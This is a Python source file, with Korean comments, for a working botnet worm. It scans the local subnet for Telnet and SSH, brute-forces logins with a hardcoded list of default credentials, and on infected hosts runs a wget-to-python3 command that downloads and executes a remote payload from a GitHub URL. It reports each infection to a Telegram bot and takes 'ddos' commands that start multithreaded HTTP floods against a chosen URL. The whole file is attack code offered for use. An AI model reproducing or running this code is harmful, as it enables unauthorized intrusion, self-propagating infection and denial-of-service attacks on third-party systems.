import socket
import subprocess
import threading
import time
import os
import sys
import requests
import ssl
import random
import string

# --- 텔레그램 봇 설정 ---
BOT_TOKEN = "여기에_발급받은_토큰_넣어"
CHAT_ID = "여기에_내_챗ID_넣어"

# --- 웜 전파용 설정 ---
PAYLOAD_URL = "https://raw.githubusercontent.com/leegyusu/worm_payload/refs/heads/main/worm_payload.py"

CREDS = [
    ("root", "root"), ("admin", "admin"), ("root", "1234"),
    ("admin", "1234"), ("root", "vizxv"), ("root", "xc3511"),
    ("root", "888888"), ("admin", "password"), ("admin", "12345"),
    ("root", "admin"), ("admin", "root"), ("root", "123456"),
    ("admin", "123456"), ("root", "12345678"), ("admin", "admin123")
]

is_attacking = False
target_url = ""
last_update_id = 0

def send_telegram(text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": CHAT_ID, "text": text[:4000]}, timeout=10)
    except:
        pass

def get_telegram_updates():
    global is_attacking, target_url, last_update_id
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
    while True:
        try:
            r = requests.get(url, params={"offset": last_update_id + 1, "timeout": 10}, timeout=15)
            data = r.json()
            if data.get("ok") and data["result"]:
                for update in data["result"]:
                    last_update_id = update["update_id"]
                    if "message" in update and "text" in update["message"]:
                        cmd = update["message"]["text"]
                        if cmd.startswith("ddos "):
                            target_url = cmd.split(" ")[1]
                            is_attacking = True
                            send_telegram(f"[*] DDoS 시작: {target_url}")
                            for _ in range(100):
                                threading.Thread(target=flood, daemon=True).start()
                        elif cmd == "stop":
                            is_attacking = False
                            send_telegram("[*] DDoS 중단.")
        except Exception:
            pass
        time.sleep(2)

def flood():
    global is_attacking, target_url
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while is_attacking:
        try:
            host = target_url.split("://")[1].split("/")[0]
            port = 443 if target_url.startswith("https") else 80
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            if port == 443:
                s = ctx.wrap_socket(s, server_hostname=host)
            s.connect((host, port))
            # HTTP Flood (헤더 랜덤화로 캐시 우회)
            ua = ''.join(random.choices(string.ascii_letters, k=20))
            req = f"GET / HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nConnection: close\r\n\r\n"
            s.send(req.encode())
            s.close()
        except Exception:
            pass

def telnet_infect(ip):
    import telnetlib
    for user, pw in CREDS:
        try:
            tn = telnetlib.Telnet(ip, 23, timeout=2)
            tn.read_until(b"login: ", timeout=2)
            tn.write(user.encode('ascii') + b"\n")
            tn.read_until(b"Password: ", timeout=2)
            tn.write(pw.encode('ascii') + b"\n")
            res = tn.read_some()
            if b"$" in res or b"#" in res:
                cmd = f"wget -qO- {PAYLOAD_URL} | python3 &\n"
                tn.write(cmd.encode('ascii'))
                tn.close()
                send_telegram(f"[+] TELNET 감염 성공: {ip}")
                return True
            tn.close()
        except Exception:
            pass
    return False

def ssh_infect(ip):
    import paramiko
    for user, pw in CREDS:
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(ip, 22, username=user, password=pw, timeout=2)
            client.exec_command(f"wget -qO- {PAYLOAD_URL} | python3 &")
            client.close()
            send_telegram(f"[+] SSH 감염 성공: {ip}")
            return True
        except Exception:
            pass
    return False

def scan_network():
    try:
        my_ip = socket.gethostbyname(socket.gethostname())
    except:
        my_ip = f"{random.randint(1, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.1"
    
    base = ".".join(my_ip.split(".")[:3])
    send_telegram(f"[*] 웜 활동 시작: {my_ip}")
    
    while True:
        for i in range(1, 255):
            target = f"{base}.{i}"
            if target == my_ip: continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.5)
                if s.connect_ex((target, 23)) == 0:
                    telnet_infect(target)
                if s.connect_ex((target, 22)) == 0:
                    ssh_infect(target)
                s.close()
            except:
                pass
        time.sleep(30)

if __name__ == "__main__":
    # 텔레그램 명령 대기 및 웜 전파 시작
    threading.Thread(target=get_telegram_updates, daemon=True).start()
    threading.Thread(target=scan_network, daemon=True).start()
    while True:
        time.sleep(10)
